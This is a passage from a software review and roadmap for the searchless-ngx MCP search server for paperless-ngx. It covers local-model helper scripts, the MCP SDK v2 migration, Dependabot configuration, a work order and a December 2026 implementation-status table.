- **jina-reranker-v3** has an official GGUF for llama.cpp ([jinaai/jina-reranker-v3-GGUF](https://huggingface.co/jinaai/jina-reranker-v3-GGUF)), but it is listwise and CC BY-NC 4.0. Check that it works with the plain `/v1/rerank` path before you rely on it.
- **Add to `docker-compose.yml` and the README:** a commented `RERANK_BASE_URL=http://host.docker.internal:8081/v1` and the `llama-server` command, next to the existing Ollama section.

### 6.7 Planned macOS helper scripts (Homebrew)

Two new scripts in `scripts/`, written for macOS's default bash 3.2 (no associative arrays, no `mapfile`). Every model and port can be changed through environment variables.

**`scripts/local-models-init.sh`** (run once, and again after model changes):
1. Check that it's running on macOS with Apple Silicon, and that Homebrew is installed; otherwise exit with instructions.
2. `brew install ollama llama.cpp`, skipping anything already installed.
3. **Ollama (chat):** start a temporary `ollama serve` if none is running, then `ollama pull ${CHAT_MODEL:-ministral-3:14b}`. This model serves as both the Open WebUI agent and the fuzzy-match helper, so only one chat model is loaded. Optionally also pull `qwen3-embedding:0.6b` with `--with-qwen-embedding`, as the licence-safe alternative.
4. **llama.cpp (embeddings):** download `jinaai/jina-embeddings-v5-text-small-retrieval-GGUF` (default quantization `Q8_0`, with `Q4_K_M` as the fallback Jina documents). Jina's documented command uses `--embedding --pooling last` ([Jina release post](https://jina.ai/news/jina-embeddings-v5-text-distilling-4b-quality-into-sub-1b-multilingual-embeddings)).
5. **llama.cpp (reranker):** download `ggml-org/Qwen3-Reranker-0.6B-Q8_0-GGUF`.
6. llama.cpp has no download-only command, so download by starting each server once with `-hf`, waiting for `/health`, then stopping it. That also works as a smoke test.
7. **Smoke tests:**
   - The embedding server returns a 1024-dimension vector for one input.
   - The reranker scores a relevant pair clearly higher than an irrelevant one, which catches the broken GGUF conversions in §6.6.
   - Ollama answers a one-line chat.
8. Print the `.env` block to paste:
   ```bash
   EMBEDDING_PROVIDER=openai
   OPENAI_BASE_URL=http://host.docker.internal:8082/v1
   OPENAI_API_KEY=local            # llama.cpp ignores it; searchless needs a non-empty value
   EMBEDDING_MODEL=jina-embeddings-v5-text-small-retrieval
   CHAT_PROVIDER=ollama
   OLLAMA_BASE_URL=http://host.docker.internal:11434/v1
   CHAT_MODEL=ministral-3:14b
   # RERANK_BASE_URL=http://host.docker.internal:8081/v1   # used once §4.3 is implemented
   ```
   It also prints the matching `OLLAMA_BASE_URL` line for the `open-webui` service in `docker-compose.yml`.

**`scripts/local-models-start.sh {start|stop|status|logs}`**:
- `start` launches three background processes with PID files in `~/.searchless/run` and logs in `~/Library/Logs/searchless/`:
  - `OLLAMA_HOST=${BIND_HOST}:11434 ollama serve`
  - `llama-server -hf <jina> --embedding --pooling last -c 8192 -ub 8192 --host ${BIND_HOST} --port 8082`
  - `llama-server -hf <reranker> --reranking --pooling rank -c 8192 -ub 8192 --host ${BIND_HOST} --port 8081`

  Jina's own example uses `-ub 32768` for the full 32k context. Searchless chunks are far shorter, so 8192 saves memory.
- Before starting, check whether a port is already in use. If Ollama is already running through `brew services` bound to `127.0.0.1`, warn that containers may not reach it.
- `status` checks each `/health` (Ollama: `/api/version`) and shows the loaded models and resident memory. `stop` stops the processes from the PID files. `logs` follows the log files.
- **Network exposure:**
  - `BIND_HOST` defaults to `0.0.0.0`, as the README already does for Ollama, so Docker can reach the servers through `host.docker.internal`. That also exposes them to the local network, so the script prints a warning.
  - Document trying `BIND_HOST=127.0.0.1` first. Whether Docker Desktop, OrbStack or Colima can reach the host's loopback through `host.docker.internal` varies by setup. Check yours and record the result in the README.
  - Optionally pass `--api-key` to `llama-server`, reusing `OPENAI_API_KEY`.
- **Optional autostart:** `install-launchd` writes per-user `launchd` jobs (`~/Library/LaunchAgents/de.hensing.searchless.*.plist`). Keep it opt-in.

**Dependencies to resolve before shipping the scripts:**
- **Jina needs the `Query:` / `Document:` prefixes (§4.5).** Today searchless embeds documents and queries the same way, with no prefix. Jina v5 works without them, but below its documented quality. Either ship the scripts after §4.5, or keep `qwen3-embedding:0.6b` through Ollama as the script default until then and offer jina as `--embedding jina`.
- **The reranker is only useful once §4.3 exists.** Until then the script can start it, but nothing calls it. Make it opt-in (`--with-reranker`) until §4.3 lands.
- **Licence:** jina-embeddings-v5 is CC BY-NC 4.0. The script should print this once, and suggest `--embedding qwen` for anyone with commercial use.
- **Check the Ollama tag `ministral-3:14b`** against the Ollama library before release, since the script relies on that exact name.
- Changing the embedding model needs a vector rebuild. The script should say so, and the README already documents the steps.

### 6.8 Side note: OCR quality
Every result in this review depends on OCR quality, and the README already says so. Mistral OCR 4 (`mistral-ocr-4-0`) exists in the EU ecosystem, but paperless 3's remote OCR currently supports only Azure. Improving OCR is a job for the paperless-gpt side, not for searchless.

---

## 7. P2 — architecture and operations

### 7.1 Embed Chroma in the server (S)
Replace `chromadb.HttpClient` with `PersistentClient(path=…)` and drop the separate container. Searchless runs sync, webhook and tools in one process, so single-process ownership is fine. Revisit sqlite-vec only if image size or Chroma's version churn becomes a real problem. LEANN doesn't fit: it recomputes embeddings at query time ([arXiv:2506.08276](https://arxiv.org/abs/2506.08276)), which means many API calls per search with cloud embeddings.

### 7.2 Split the semantic layer into its own module (M), issue #1 point 3
Define a small interface:
- `index(doc)`
- `delete(id)`
- `search(query, doc_ids=None, k)` → document-level hits
- `signature()`

Possible backends: Chroma (default), sqlite-vec, and a future paperless semantic endpoint if one ever lands upstream. This is the seam Chris and Henning discussed in issue #1, and it makes §4.3 and §4.4 testable in isolation.

### 7.3 Sync efficiency (S)
- **Where:** `sync_job.py:106` re-embeds whenever `modified` changes, including tag-only edits.
- **Fix:** store a hash of the embedded text, including the context header from §4.4. Changed metadata with unchanged text means updating the stored metadata, not re-embedding. That saves API cost when paperless-gpt or workflows retag in bulk.
- Paperless workflows have no "deleted" trigger (only added, updated, consumption, scheduled and manual), so the `deleted` branch in `app.py:90` never fires. Deletions are handled by periodic reconciliation; document that.

### 7.4 Observability (S)
Structured logs per tool call (§5.3) and a `/metrics` or extended `/sync/status`: chunks, documents, last sync, embedding signature, error counts.

### 7.5 Upstream (ongoing)
Upstream PR #14489 (opt-in semantic search on paperless's LLM index) was closed because it was AI-authored and had no fresh feature request, not because the feature was rejected. If you want paperless's own index usable from searchless, open a feature-request discussion in your own words for a read-only, permission-limited semantic mode on `/api/documents/`. List searchless as a downstream user, and invite the PR author (yashgo0018), who runs the feature on a fork.

### 7.6 Move to MCP Python SDK v2 (M)

**Naming, to avoid confusion:** searchless uses the `FastMCP` class that ships inside the official SDK (`mcp`). In SDK v2 that class is now **`MCPServer`**. This is what "lifting it to FastMCP v2" means here. Separately, Prefect's standalone `fastmcp` package exists, now at 4.x and itself built on SDK v2; it's covered under "Alternative" below.

- **Why now:**
  - SDK 2.0.0 came out on 28 Jul 2026, and 1.x is in maintenance mode with security fixes only ([v2.0.0 notes, summarised by issoh.co.jp](https://www.issoh.co.jp/md/tech/18273)).
  - `pip install mcp` now installs 2.x ([What's new](https://py.sdk.modelcontextprotocol.io/whats-new/)).
  - Structured output, tool annotations and the newer protocol revisions (§5.1) all land in v2 first.
  - The `mcp<2` pin from §3.6 is a stopgap, not a destination.
- **What changes in searchless** ([official migration guide](https://py.sdk.modelcontextprotocol.io/migration/index.md)):

  | Where | v1 today | v2 |
  |---|---|---|
  | `server/mcp_tools.py:8` | `from mcp.server.fastmcp import FastMCP, Context` | `from mcp.server.mcpserver import MCPServer, Context` |
  | `server/mcp_tools.py:21–35` | `FastMCP("paperless-mcp-server", stateless_http=True, host=…, port=…, transport_security={…})` | `MCPServer(name="paperless-mcp-server", instructions=…)`, with all transport options moved to `streamable_http_app(stateless_http=True, transport_security=TransportSecuritySettings(…))`. Pass `instructions` **by keyword**, because the positional order changed. |
  | `server/app.py:35, 46` | `mcp.streamable_http_app()`, lifespan via `mcp_asgi_app.router.lifespan_context(app)` | Build the app at module level and enter `async with mcp.session_manager.run():` in the FastAPI lifespan; otherwise requests fail with "Task group is not initialized". |
  | Allowed hosts | `["mcp-server", "mcp-server:8001", "localhost", "127.0.0.1"]` | Host protection now matches entries **including the port**, and is on by default for localhost. Bare `Host: localhost` gets `421`. List `localhost:8001` and `127.0.0.1:8001`, and combine this with the configurable `MCP_ALLOWED_HOSTS` from §3.4. |
  | `ctx.info(...)` calls (`mcp_tools.py:149, 155, 311, 359, 449`) | Context logging helpers | Still work but emit `MCPDeprecationWarning`; switch to normal logging (loguru), or MCP progress notifications if Open WebUI shows them. |
  | Tool errors | Exceptions or Markdown error text | Raise `ToolError` (or return `is_error=True`) for failures the LLM should see; `MCPError` now becomes a JSON-RPC error instead. |
  | Result fields in tests | camelCase (`structuredContent`, `isError`) | snake_case attributes; wire format via `model_dump(by_alias=True, mode="json")`. |
  | Dependencies | `mcp>=1.13,<2` | `mcp>=2,<3`, `sse-starlette>=3`. Minimums rise for pydantic (≥2.12), anyio (≥4.9) and typing-extensions; `opentelemetry-api` becomes required. The SDK switches to `httpx2`; searchless's own `PaperlessAPIClient` keeps `httpx`, which stays a direct dependency. |
  | `scripts/test_mcp_raw.py` | Sends `Host: localhost` | Send `Host: localhost:8001`, or 421; plus the bearer header from §3.4. |
- **Order of work:**
  1. Lockfile and `mcp<2` pin (§3.6).
  2. Auth middleware (§3.4). It's plain ASGI and independent of the SDK, so it survives the migration unchanged.
  3. Migration on a branch, running the existing test suite.
  4. Add an end-to-end test that starts the app, performs `initialize` → `tools/list` → `tools/call` over Streamable HTTP with a bearer token, and checks the Host-header rules. This catches the lifespan and 421 pitfalls that unit tests miss.
  5. Manual check with your Open WebUI version: import, tool discovery, one call per tool.
  6. Only then build on v2 features: `outputSchema` / `structured_content`, `readOnlyHint` annotations and server `instructions` (§5.1, §3.3).
- **Alternative: Prefect's standalone FastMCP 4.** It sits on SDK v2 and adds server middleware, built-in auth providers (bearer and JWT verification), tool transforms and more. In exchange it's a larger, fast-moving dependency (3.0 in Feb 2026, 4.x since Sep 2026). Migrating from SDK v1's `FastMCP` is mostly an import change (`from fastmcp import FastMCP`, `streamable_http_app()` → `http_app()`) ([FastMCP upgrade guide](https://gofastmcp.com/docs/getting-started/upgrading/from-mcp-sdk-v2)).

  **Recommendation:** stay with the official SDK. Searchless needs six tools, a bearer token and Streamable HTTP, all of which the SDK covers without the extra surface. Reconsider FastMCP 4 only if you later want its middleware, for example per-tool rate limits or response-size limits.

### 7.7 Dependabot and dependency hygiene (S)

Needs the committed `uv.lock` from §3.6 first. Without a lockfile, Dependabot can't update the locked versions, and builds stay unreproducible.

- **`.github/dependabot.yml`** covering every ecosystem the repo uses:

  | Ecosystem | Files | Notes |
  |---|---|---|
  | `uv` | `pyproject.toml`, `uv.lock` | Weekly. Group minor and patch updates into one PR. Majors get their own PRs. **Ignore `mcp` majors until §7.6 is merged**, so Dependabot doesn't reopen the 2.x upgrade as a broken PR. |
  | `docker` | `docker/Dockerfile` (`python:3.15-slim`) | Weekly. |
  | `docker-compose` | `docker-compose.yml` (`chromadb/chroma:1.5.2`, `open-webui:main`) | `open-webui:main` is a moving tag that Dependabot can't track. Pin a released Open WebUI version, so updates arrive as reviewable PRs and the MCP and auth behaviour stays known. |
  | `github-actions` | `.github/workflows/ci.yml` | Weekly, grouped (checkout, buildx, login, metadata, build-push). |

- **Keep Chroma client and server together.** The `chromadb` Python package (uv) and the `chromadb/chroma` image (Compose) must stay compatible. Put them in one **multi-ecosystem group** so they update in the same PR ([GitHub docs](https://docs.github.com/en/enterprise-cloud@latest/code-security/tutorials/secure-your-dependencies/configuring-multi-ecosystem-updates)). This becomes unnecessary once Chroma is embedded (§7.1).
- **Cooldown of 4–7 days** on all ecosystems, so brand-new releases (and the occasional hijacked package) don't land straight away. The uv docs recommend matching any uv `exclude-newer` setting to Dependabot's cooldown ([uv docs](https://docs.astral.sh/uv/guides/integration/dependabot/index.md)).
- **Turn on Dependabot alerts and security updates** in the repository settings. This is a settings change, not part of the YAML file. As an example of why it matters, FastMCP's 3.4.1 notes describe a 2026 Starlette CVE that had previously been constrained only through `mcp`'s own dependency ([FastMCP changelog](https://gofastmcp.com/changelog.md)).
- **CI on Dependabot PRs:** the existing `ci.yml` already builds the image and runs pytest. Add the end-to-end MCP test from §7.6 so updates to `mcp`, `starlette` or `fastapi` are checked against the real transport. Optional later: auto-merge for grouped patch updates when CI is green.
- **Known gap:** Dependabot's uv support updates direct dependencies but has been reported not to refresh some locked versions in `uv.lock` ([discuss.python.org](https://discuss.python.org/t/updating-uv-lock-with-dependabot/107320)). If that shows up, add a monthly workflow that runs `uv lock --upgrade` and opens a PR. Renovate's lock-file maintenance is the alternative if you'd rather use one tool for everything.

---

## 8. Suggested order

| Step | Items | Effort | Index rebuild |
|---|---|---|---|
| 0 | **3.6 pin `mcp<2` plus lockfile (fresh builds are broken now)**, then 7.7 Dependabot (ignoring `mcp` majors) | S | no |
| 1 | 3.2, 3.3, 3.4 (auth plus `changeme` prefill in the import profile, `.env.example` and docs), 3.5 | S each | no |
| 1b | **7.6 migrate to MCP SDK v2** (`FastMCP` → `MCPServer`) plus an end-to-end MCP test; then drop the `mcp` ignore from Dependabot | M | no |
| 2 | 4.1 (discovery and `custom_field_query`), 4.7, 5.1 (annotations, paging) | M | no |
| 3 | 5.3 evaluation set and logging (measure before changing ranking) | M | no |
| 4 | **One rebuild:** 3.1 cosine, 4.4 chunking and context header, 4.5 query/document split, optional model switch from §6.2, 7.1 embedded Chroma | M–L | **yes** |
| 4b | §6.7 macOS scripts `local-models-init.sh` / `local-models-start.sh` (after 4.5; reranker opt-in until step 5) | S–M | no |
| 5 | 4.3 hybrid + RRF + one result per document, then reranker (llama.cpp `/v1/rerank`, Qwen3-Reranker-0.6B, startup check; §6.5–6.6) | M | no |
| 6 | 4.2 `aggregate_documents` (document totals), 4.6 fuzzy cascade, 7.3 content hash | M | no |
| 6b | 4.2 `extract_line_items` with cache and plausibility check (needs 7.3 and 4.6) | M–L | no |
| 7 | 7.2 module split, 5.2 paperless AI tools, 7.5 upstream discussion | M–L | no |

---

## 9. Points from the June 2026 review not covered above

- **Relevance cutoff:** drop results below a minimum similarity before returning them. Only meaningful once the score is a real cosine similarity (§3.1); tune it with the golden set.
- **Query transformation (HyDE / multi-query)** for vocabulary-mismatched questions, behind a flag. Low priority now that the agent re-queries on its own (§2).
- **Per-tool RBAC scopes and rate limiting** on top of the bearer token (§3.4), plus a structured audit log of tool calls (partly covered by the tool-call log in §5.3).
- **Container resource limits** (CPU/memory) in `docker-compose.yml`.
- **Observability:** Prometheus metrics (sync counts, search and rerank latency, embedding/chat tokens and cost), optional OpenTelemetry tracing, secret redaction in logs (extends §7.4).
- **Module split, stage 1:** a `SemanticIndex` facade (`semantic/index.py`) as the single entry point for `server/`, before any standalone service (§7.2).

---

## 10. Implementation status (v0.6.0, December 2026)

Steps 0–4 of §8 are done on branch `improvements-2026-12`.

| Item | Status | Notes |
|---|---|---|
| 3.1 cosine distance | ✅ | Relevance is now `1 − cosine distance`; part of the single rebuild. |
| 3.2 v3 keyword search | ✅ | Bare keywords expand to `(q) OR notes.note:(q) OR custom_fields.value:(q)` (paperless parses Whoosh-compatible syntax); queries with syntax pass through. API v10. |
| 3.3 untrusted content | ✅ | Markdown images, links and HTML stripped; dynamic fences; labels; server instructions; README guidance. |
| 3.4 bearer auth | ✅ | Plain ASGI middleware, `changeme` quick start, `MCP_ALLOWED_HOSTS`. Rate limiting is still open. |
| 3.5 pinned models | ✅ | `mistral-small-2603` (`reasoning_effort="none"`), `gemini-3.5-flash-lite`, `ministral-3:8b`, `mistral-embed-2312`. |
| 3.6 lockfile | ✅ | `uv.lock`, `uv sync --frozen`. **Also found:** the merged Dependabot bump to `python:3.15-slim` broke the build (onnxruntime has no cp315 wheels), so the image is back on 3.14 and Dependabot ignores ≥3.15. A `.dockerignore` now keeps `.env` out of the image. |
| 4.1 custom fields | ✅ | Discovery via `get_paperless_master_data()`; `custom_fields` on both search tools, validated against field names, types and select labels; semantic search restricted with `$in` (cap 1000 docs). |
| 4.4 chunking | ✅ | Structure-aware, about 400 tokens, single chunk for short documents, notes chunk, context header embedded only, `truncated` flag. The header is deterministic; an LLM-generated context for long documents is still open. |
| 4.5 query/document split | ✅ | **Correction to §4.5/§6.2:** `gemini-embedding-2` rejects `task_type`; it uses prompt prefixes (`task: search result \| query: …` / `title: … \| text: …`). Only `gemini-embedding-001` uses task types. |
| 4.7 time ranges | ✅ | Deterministic DE/EN patterns plus a `dateparser` fallback for "seit <date>". |
| 5.1 tool design | ✅ partly | Annotations, `find`/`offset`/`max_chars`, `response_format`, result-count warnings. Not done: `structuredContent`/`outputSchema`. Tools return Markdown with `structured_output=False`, because SDK v2 would otherwise duplicate every answer as `{"result": …}`. |
| 5.3 evaluation | ✅ reduced | Synthetic DE/EN regression corpus (recall@5 1.00, MRR 0.96 on the lexical test embedder), opt-in `TOOL_LOG_PATH`, golden-set template. The real-archive golden set is still deferred. |
| 6.2 defaults | ✅ | `gemini-embedding-2` at 1536 dimensions; Qwen3 stays the local default; jina-v5 documented (CC BY-NC). |
| 7.1 embedded Chroma | ✅ | `PersistentClient` at `/data/chroma`; the chromadb service is removed. |
| 7.3 content hash | ✅ | Metadata-only update when the embedded text (body, notes, header) is unchanged. Because the header contains title, tags and fields, retagging still re-embeds, which is correct. |
| 7.6 SDK v2 | ✅ | `MCPServer`, `session_manager.run()` in the lifespan, `ToolError`, host list with ports, end-to-end test. |
| 7.7 Dependabot | ✅ | uv, docker, docker-compose, actions; grouped; 5-day cooldown. No multi-ecosystem Chroma group is needed any more (Chroma is embedded). Turning on Dependabot alerts and security updates is a repository setting that still needs to be done by hand. |
| Bonus | ✅ | Semantic search returns one card per document (part of §4.3). |

**Next (unchanged from §8):** 4.3 hybrid search with RRF and a reranker, 4.2 aggregation, 4.6 fuzzy cascade, 6.7 macOS scripts, 7.2 module split (with Chris), 5.2, 7.4, 7.5.

---

## Sources

- Code: [hensing/searchless-ngx](https://github.com/hensing/searchless-ngx) @ `c09b0fa`; issue [#1](https://github.com/hensing/searchless-ngx/issues/1). [paperless-ngx/paperless-ngx](https://github.com/paperless-ngx/paperless-ngx) `dev` @ 3.6.1: `docs/migration-v3.md`, `docs/api.md`, `src/paperless_ai/`
- Agentic retrieval and context engineering: [Atolio](https://www.atolio.com/blog/enterprise-search-is-better-than-you-imagine), [AI Engineer talk](https://ai.engineer/talks/ynJyIKwjonM-agentic-search-context-engineering), [Keyword search is all you need](https://arxiv.org/abs/2602.23368)
- Hybrid search and reranking: [StackAI](https://www.stackai.com/insights/retrieval-augmented-generation-(rag)-best-practices-for-enterprise-ai-chunking-embeddings-reranking-and-hybrid-search-optimization), [aboullaite](https://aboullaite.me/rag-revisited-2026/), [Indexical](https://indexical.dev/knowledge/what_are_the_best_hybrid_search_reranking_strategies_for_production_rag_systems_in_2026.php)
- Chunk context: [Anthropic Contextual Retrieval](https://www.anthropic.com/news/contextual-retrieval), [Late Chunking](https://arxiv.org/abs/2409.04701), [Reconstructing Context](https://arxiv.org/abs/2504.19754)
- Tool design: [Anthropic](https://www.anthropic.com/engineering/writing-tools-for-agents), [Block](https://engineering.block.xyz/blog/blocks-playbook-for-designing-mcp-servers), [Microsoft](https://microsoft.github.io/mcp-azure-security-guide/adoption/build/tool-design/)
- Security: [Willison, lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/), [Schneier on Notion](https://www.schneier.com/blog/archives/2025/09/abusing-notions-ai-agent-for-data-theft.html)
- MCP SDK and dependencies: [MCP SDK v2 migration guide](https://py.sdk.modelcontextprotocol.io/migration/index.md), [What's new in v2](https://py.sdk.modelcontextprotocol.io/whats-new/), [SDK v2 release summary](https://www.issoh.co.jp/md/tech/18273), [FastMCP upgrade guide](https://gofastmcp.com/docs/getting-started/upgrading/from-mcp-sdk-v2), [FastMCP changelog](https://gofastmcp.com/changelog.md), [uv + Dependabot](https://docs.astral.sh/uv/guides/integration/dependabot/index.md), [Dependabot multi-ecosystem groups](https://docs.github.com/en/enterprise-cloud@latest/code-security/tutorials/secure-your-dependencies/configuring-multi-ecosystem-updates), [uv.lock refresh issue](https://discuss.python.org/t/updating-uv-lock-with-dependabot/107320), [Open WebUI MCP](https://docs.openwebui.com/features/extensibility/mcp.md)
- Vector stores: [Chroma configuration](https://docs.trychroma.com/docs/collections/configure), [LEANN](https://arxiv.org/abs/2506.08276)
- Models: [Mistral Small 4](https://docs.mistral.ai/models/mistral-small-4-0-26-03.md), [Mistral changelog](https://docs.mistral.ai/getting-started/changelog/?date=2026-10-06), [Ministral 3](https://arxiv.org/html/2601.08584v1), [Mistral Multimodal Embed](https://dataconomy.com/2026/12/01/mistral-unveils-open-weight-clipstral-multimodal-embedding/), [jina-embeddings-v5](https://jina.ai/news/jina-embeddings-v5-text-distilling-4b-quality-into-sub-1b-multilingual-embeddings), [jina-reranker-v3](https://arxiv.org/abs/2509.25085), [Qwen3-Embedding](https://huggingface.co/Qwen/Qwen3-Embedding-0.6B), [Qwen3-Reranker](https://hub.docker.com/r/aistaging/qwen3-reranker-vllm), [Qwen3-Reranker GGUF fix](https://huggingface.co/cicaba/Qwen3-Reranker-0.6B-GGUF-llamacpp-fixed), [Ollama rerank gap (RAGFlow)](https://najnesnaj.github.io/ragflow/vllm), [EmbeddingGemma 2](https://ai.google.dev/gemma/docs/embeddinggemma), [Gemini Embedding 2](https://ai.google.dev/gemini-api/docs/models/gemini-embedding-2), [Gemini task types](https://docs.cloud.google.com/vertex-ai/docs/generative-ai/model-reference/text), [Gemini latest models](https://ai.google.dev/gemini-api/docs/generate-content/latest-model)
